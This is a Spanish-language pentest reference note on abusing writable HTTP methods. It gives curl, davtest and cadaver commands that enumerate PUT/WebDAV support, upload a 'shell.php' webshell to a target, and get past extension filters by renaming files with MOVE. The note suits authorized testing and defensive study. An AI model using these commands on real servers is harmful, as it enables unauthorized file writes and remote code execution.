---
tipo: meta
aliases:
  - WebDAV
  - PUT upload
  - métodos HTTP peligrosos
  - dangerous HTTP methods
tags:
  - meta/referencia
  - dominio/web
---

# Métodos HTTP escribibles - matriz de referencia

> [!info] Referencia pura, no un zettel
> Enumerar métodos HTTP y escribir un archivo directo cuando el server acepta `PUT`/WebDAV — sin formulario. Es un **vector de subida** ([[MOC - File upload]]) y parte de la enumeración de [[MOC - Reconocimiento web]]. El payload es [[Webshell]].

Distinto del **verb tampering** de [[Control de acceso bypass - matriz de referencia]]: allá se cambia el verbo para **saltar un control** sobre un endpoint que ya existe; acá se **escribe un archivo nuevo** y se ejecuta.

## Enumerar y escribir

| Paso | Comando | Qué indica |
|---|---|---|
| Enumerar métodos | `curl -i -X OPTIONS http://host/` | `Allow:`/`Public:` con `PUT`, `DELETE`, `MOVE`, `PROPFIND` → PUT o WebDAV habilitado |
| Escribir archivo | `curl -X PUT http://host/shell.php -d @shell.php` | `201 Created` → subido; pedirlo para ejecutar |
| Escribir (alt) | `curl -T shell.php http://host/shell.php` | Ídem con `-T` |
| Auditar WebDAV | `davtest -url http://host/` | Qué extensiones acepta y cuáles **ejecuta** |
| Sesión interactiva | `cadaver http://host/` → `put shell.php` | Cliente WebDAV |

## Si PUT bloquea la extensión ejecutable

Subir como extensión permitida y renombrar con `MOVE` (WebDAV), o encadenar con la validación de formulario → [[File upload bypass - matriz de referencia]]. El payload sigue siendo [[Webshell]] → [[Webshells - matriz de referencia]].
